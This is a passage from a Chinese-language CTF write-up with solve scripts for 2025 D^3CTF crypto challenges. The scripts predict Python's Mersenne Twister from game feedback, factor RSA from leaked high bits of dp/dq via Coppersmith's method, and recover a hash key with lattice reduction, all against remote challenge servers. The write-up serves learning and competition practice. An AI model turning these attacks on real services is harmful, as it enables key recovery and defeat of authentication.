            for i in range(len(current_guess)):
                rng_counter = random_position + 2 * i + 1
                guess_i = current_guess[i]
                result_i = current_result[i]
                if (
                    ((guess_i < x_l) and (result_i == 'smaller'))
                    or ((guess_i > x_r) and (result_i == 'bigger'))
                ):
                    current_randoms.append('000' + '?' * 29)
                    current_positions.append(rng_counter)
                    self.bit_counter += 3

            HIGH_BITS = 6
            LOW_BITS = 32 - HIGH_BITS
            if is_win:
                known_number = x_l - 1
                current_randoms = [f'{known_number:032b}'] + current_randoms
                current_positions = [random_position] + current_positions
                self.bit_counter += 32
            else:
                known_number = (x_l + x_r) // 2 - 1
                known_number = known_number >> LOW_BITS
                current_randoms = [f'{known_number:0{HIGH_BITS}b}' + '?' * LOW_BITS] + current_randoms
                current_positions = [random_position] + current_positions
                self.bit_counter += HIGH_BITS
                pass

            self.randoms.extend(current_randoms)
            self.positions.extend(current_positions)

        cnt = 0
        interval_prob = [(1, 2**32-1, 1.)]
        while (cnt < 63):
            cnt += 1
            # get mid
            mid = self.find_mid(interval_prob)
            self.conn.recvuntil('give me a number > ')
            self.conn.sendline(str(mid))
            feedback = self.conn.recvline().decode().strip()
            if feedback == 'your number is too big':
                more_prob = 0.1
                less_prob = 0.9
                self.rng_counter += 2
                current_guess.append(mid)
                current_result.append('smaller')
            elif feedback == 'your number is too small':
                more_prob = 0.9
                less_prob = 0.1
                self.rng_counter += 2
                current_guess.append(mid)
                current_result.append('bigger')
            elif feedback == 'you win':
                x_l = mid
                x_r = mid
                extend_randoms(True)
                return
            else:
                print("Unexpected feedback:", feedback)
                raise Exception
            # Update intervals
            new_interval_prob = []
            for l, r, prob in interval_prob:
                if mid < l:
                    new_interval_prob.append((l, r, prob * more_prob))
                elif mid > r:
                    new_interval_prob.append((l, r, prob * less_prob))
                else:
                    if (l <= mid - 1):
                        new_interval_prob.append((l, mid-1, prob * less_prob))
                    if (mid + 1 <= r):
                        new_interval_prob.append((mid+1, r, prob * more_prob))
            interval_prob = new_interval_prob
        best_interval = (0, 0, 0)
        best_density = 0.0
        for l, r, prob in interval_prob:
            if prob / (r - l + 1) > best_density:
                best_density = prob / (r - l + 1)
                best_interval = (l, r, prob)
        l, r, prob = best_interval
        self.conn.recvuntil('give me a number > ')
        guess = (l + r) // 2
        self.conn.sendline(str(guess))
        feedback = self.conn.recvline().decode().strip()
        if feedback == 'you win':
            x_l = guess
            x_r = guess
            extend_randoms(True)
        else:
            x_l = guess - 2**24
            x_r = guess + 2**24
            self.fail_counter += 1
            if feedback == 'your number is too big':
                self.rng_counter += 2
                current_guess.append(mid)
                current_result.append('smaller')
            elif feedback == 'your number is too small':
                self.rng_counter += 2
                current_guess.append(mid)
                current_result.append('bigger')
            extend_randoms(False)

    def solve_mt(self):
        my_bits = []
        current_position = -1
        for i in range(len(self.randoms)):
            current_bits = '?' * 32 * (self.positions[i] - 1 - current_position)
            current_bits += self.randoms[i]
            current_position = self.positions[i]
            my_bits.append(current_bits)
        my_bits = ''.join(my_bits)
        # Call MT solver
        io = process(['sage', 'maple_server.py'])
        io.sendlineafter('> ', my_bits)
        io.recvuntil('AOLIGEI: ')
        state = eval(io.recvline())
        r = random.Random()
        r.setstate(state)
        for i in range(self.rng_counter):
            r.getrandbits(32)
        io.close()
        return r

    def gao_2(self):
        part_1_counter = 0
        for i in trange(2200):
            self.gao_2_one()
            part_1_counter += 1
            if self.fail_counter == 87:
                break
        # Try to recover MT
        print(f'{self.bit_counter = }')
        print(f'dest = {624 * 32 = }')
        # to question mask
        r = self.solve_mt()
        for i in trange(2200 - part_1_counter):
            self.conn.recvuntil('give me a number > ')
            self.conn.sendline(str(r.randint(1, 2**32 - 1)))
            feedback = self.conn.recvline().decode().strip()
            if feedback != 'you win':
                raise Exception("GG")

    def gao(self):
        self.gao_1()
        self.gao_2()
        self.conn.interactive()

if __name__ == '__main__':
    g = Gao()
    g.gao()
```

```python
import random
from contextlib import contextmanager
from time import perf_counter

from gf2bv import LinearSystem
from gf2bv.crypto.mt import MT19937

@contextmanager
def timeit(task_name):
    start = perf_counter()
    try:
        yield
    finally:
        end = perf_counter()
        print(f"{task_name} took {end - start:.2f} seconds")

def mt19937_server():
    LENGTH = 624 * 32

    my_bits = input('> ')
    bits_cnt = 0
    for i in range(len(my_bits)):
        if my_bits[i] != '?':
            bits_cnt += 1
        if bits_cnt == LENGTH:
            known_bits = my_bits[:i+1]
            known_bits = known_bits + '?' * (-len(known_bits) % 32)
            break
    else:
        raise ValueError(f'Not enough known bits provided. Need at least {LENGTH} bits.')

    temp = []
    bits = []
    for i in range(0, len(known_bits), 32):
        segment = known_bits[i:i+32]
        # nn = prng.getrandbits(32)
        # Assume ? is behind the known bits
        segment = segment.replace('?', '')
        bits.append(len(segment))
        temp.append(int(segment, 2) if segment else 0)

    out = temp
    lin = LinearSystem([32] * 624)
    mt = lin.gens()

    rng = MT19937(mt)
    with timeit("generate system"):
        zeros = []
        for b, t in zip(bits, out):
            if b == 0:
                rng.getrandbits(32)
            else:
                zeros.append(rng.getrandbits(b) ^ t)
        zeros.append(mt[0] ^ 0x80000000)
    print("solving...")
    with timeit("solve_one"):
        sol = lin.solve_one(zeros)
    print("solved", sol[:10])

    rng = MT19937(sol)
    pyrand = rng.to_python_random()
    print(f'AOLIGEI: {pyrand.getstate()}')

if __name__ == "__main__":
    mt19937_server()
```

---

## d3sysv2

可能能参考的论文：https://eprint.iacr.org/2022/1163.pdf

不过前年泄露的是 LSB，这次泄露的是 MSB，感觉就对着论文复现一下

但是 step 1 求出来的是 k', l' mod e，记为 ke, le，还不是 k',
l'，我们的目的是求出 k', l'

已知条件 k'l' = c, k'= ke + rp* e, l' = le + rq * e ，其中 rp, rq
未知且为 153 bit，ke, le, e, c 则是已知的。如何求出 rp, rq?

这就是已知 p 低位分解 emmmmm

求解完之后 step2 同样是个已知部分 p 分解，用 small_root
求解的话需要仔细调调参，不然 5 秒的限制是过不去的。

```python
from Crypto.Util.number import long_to_bytes,bytes_to_long, getPrime, inverse
from hashlib import sha256
from pwn import remote
import time

nbit = 3072
blind_bit = 153
unknownbit = 983
e_bit = 170

alpha = 170. / 3072.
gamma = 153. / 3072.
delta = 983. / 3072.

print('MSB case')
assert nbit//2-2*e_bit - blind_bit > unknownbit
print('Bound check pass')

while True:
    # conn = remote('127.0.0.1', int(10001))
    conn = remote('35.220.136.70', int(31539))

    conn.recvuntil(b'option >')

    bgt = time.time()
    conn.sendline(b'G')
    conn.recvuntil(b'dp,dq:')
    dp_M, dq_M = eval(conn.recvline())
    conn.recvuntil(b'n,e:')
    n,e = eval(conn.recvline())[0]

    # step 1
    N = n
    A_ = 2**(2*unknownbit)*e**2*dp_M*dq_M // N
    # assert A_+1 == real_k_*real_l_

    k_pl_ = (1 - (A_+1)*(N-1)) % e
    # assert (real_k_ + real_l_)%e == k_pl_

    P.<x> = PolynomialRing(Zmod(e))
    f = x*(k_pl_-x) - (A_+1)
    k_ = int(f.roots()[0][0])
    l_ = int(f.roots()[1][0])

    # assert k_ == real_k_ % e or k_ == real_l_ % e
    # assert l_ == real_k_ % e or l_ == real_l_ % e

    P.<x> = PolynomialRing(Zmod(A_+1))
    f = e * x + k_
    f = f.monic()
    tmp = f.small_roots(X=2**blind_bit, beta=0.43, epsilon=0.02)
    if len(tmp) ==0:
        continue
    k_h = tmp[0]
    rec_k = int(k_h * e + k_)

    print(time.time()-bgt)

    # step 2

    a = (e*dp_M*2**unknownbit + rec_k -1) * inverse_mod(e, rec_k*N)

    PR.<xx> = PolynomialRing(Zmod(rec_k * N))

    f_MSB = xx + a

    tmp = f_MSB.small_roots(X=2 ** unknownbit, beta=0.46, epsilon=0.0165)
    print(time.time() - bgt)
    if len(tmp) ==0 or time.time() - bgt > 5:
        continue

    rec_dp = dp_M*2**unknownbit + tmp[0]
    rec_dp = int(rec_dp)

    rec_p = (e*rec_dp-1)//rec_k+1
    assert N % rec_p == 0
    rec_q = N // rec_p
    d = inverse_mod(e, (rec_p-1)*(rec_q-1))

    conn.recvuntil(b'option >')
    conn.sendline(b'F')
    conn.recvuntil(b'Encrypted Token: ')
    c = int(conn.recvline()[:-1].decode(), 16)
    token = power_mod(c, d, N)
    tokenhash = sha256(long_to_bytes(token)).hexdigest()
    conn.sendline(tokenhash.encode())

    print(time.time()-bgt)
    print(conn.recvline())
    print(conn.recvline())
    conn.close()
    break
```

---

## d3fnv

题目给出最多 65 组

\[r_i = \sum_{j=0}^{n} x_{i,j} k^j \mod
p\]

其中 p 和 r_i 已知， x_i 是小的，k 和 p 的比特数相同， x_i, k 未知。然后 x_0
是 [0, 2^14] 以内的， 其余都是 [-127,127] 以内的。

**垂直格的局限性**：由于 x_i
并不是均匀的，x_0 有点大，导致垂直格出来的向量是不正确的，存在误差。

然后乱搞了一下，在第二个垂直格那个地方增加了一个系数，然后就发现可以恢复出正确的 x_i。虽然有少数的 x_i
是错误的的，是被复合过的，但是仍然是能恢复出大部分的 k^j，然后找出那个生成元就行（由于可能生成元被覆盖，因此多跑几次就能出结果）

```python
def find_ortho_fp(*vecs):
    assert len(set(len(v) for v in vecs)) == 1
    L = block_matrix(ZZ, [[matrix(vecs).T, matrix.identity(len(vecs[0]))], [ZZ(p), 0]])
    print("LLL", L.dimensions())
    nv = len(vecs)
    L[:, :nv] *= p
    L = L.LLL()
    ret = []
    for row in L:
        if row[:nv] == 0:
            ret.append(row[nv:])
    return matrix(ret)

def my_find_ortho_zz(*vecs):
    assert len(set(len(v) for v in vecs)) == 1
    L = block_matrix(ZZ, [[matrix(vecs).T, 128 * matrix.identity(len(vecs[0]))]])
    print("LLL", L.dimensions())
    nv = len(vecs)
    L[0,nv] = 1
    L[:, :nv] *= p
    L = L.LLL()
    ret = []
    for row in L:
        if row[:nv] == 0:
            ret.append(row[nv:])
    return matrix(ret)

def get_xs(value, x, key):
    res = []
    k_1 = inverse_mod(key, p)
    for c in value[::-1]:
        newx = x ^^ ord(c)
        res.append(x - newx)
        x = newx * k_1 % p
    res.append(x)
    return res

def H4sh(value, key):
    length = len(value)
    x = int(ord(value[0]) << 7) % p
    for c in value:
        x = ((key * x) % p) ^^ ord(c)
    x ^^= length
    return x

from pwn import remote

while True:
    # conn = remote('127.0.0.1', int(10007))
    conn = remote('35.241.98.126', int(30222))
    conn.recvuntil(b'option >')
    conn.sendline(b'G')
    p = int(conn.recvline()[4:-1])
    # key = int(conn.recvline()[4:-1])
    F = GF(p)
    N = 64

    m = N
    n = 32

    ts = []
    rds = []
    for i in range(N):
        conn.recvuntil(b'option >')
        conn.sendline(b'H')
        conn.recvuntil(b'Token Hash: ')
        random_token_hash = int(conn.recvline()) ^^ 32
        ts.append(random_token_hash)
        # rds.append(conn.recvline()[:-1].decode())
    # conn.close()

    # xs = []
    # tmp = [pow(int(key), int(_), int(p)) for _ in range(n+1)]
    # for i in range(N):
    #     xs.append(get_xs(rds[i], ts[i], key))
    #     assert vector(F, xs[i])*vector(F, tmp) == ts[i]
    # X = Matrix(ZZ, xs)

    Mhe = find_ortho_fp(ts)
    MOrtho = Mhe[: m - n-1]
    # assert Matrix(ZZ,MOrtho)*Matrix(ZZ, xs) == zero_matrix(m-n-1, len(xs[0]))
    Lxx = my_find_ortho_zz(*MOrtho).T

    def is_X(line):
        for i in range(n+1):
            tmp = [abs(_) for _ in X.T[i]]
            if all(abs(_) in tmp for _ in line):
                 print(i, 'bingo')
                 return True
        return False

    rec_Lx = []
    for i in range(33):
        ttt = [Lxx.T[i][0]]+ [_ >>7 for _ in Lxx.T[i][1:]]
        # if is_X(ttt):
        #     cnt += 1
        rec_Lx.append(ttt)

    reck = None
    rec_ks = Matrix(F, rec_Lx).solve_left(vector(F,ts))
    for idx, ele in enumerate(rec_ks):
        if ele == 1:
            continue
        cnt = 0
        for i in range(33):
            if power_mod(ele, i, p) in rec_ks:
                cnt += 1
        print(idx, cnt)
        if cnt > 15:
            reck = p - ele if cnt ==17 else ele
            print('find key', reck)
            break
    if reck is None:
        continue

    conn.recvuntil(b'option >')
    conn.sendline(b'F')
    conn.recvuntil(b'Here is a random token x: ')
    random_token = conn.recvline()[:-1].decode()
    token_hash = H4sh(random_token, int(reck))

    conn.sendline(str(token_hash).encode())
    conn.recvuntil(b'Could you tell the value of H4sh(x)? ')
    msg = conn.recvline()
    print(msg)
    if b'again' in msg:
        reck = p - reck
        conn.recvuntil(b'option >')
        conn.sendline(b'F')
        conn.recvuntil(b'Here is a random token x: ')
        random_token = conn.recvline()[:-1].decode()
        token_hash = H4sh(random_token, int(reck))

        conn.sendline(str(token_hash).encode())
    conn.interactive()

    break
```

2025 D^3CTF 部分题解

<http://s1um4i.com/2025-D3CTF/>

###### 作者

S1uM4i

###### 发布于

2025-06-01

###### 更新于

2025-06-01

###### 许可协议

#[Writeup](/tags/Writeup/)
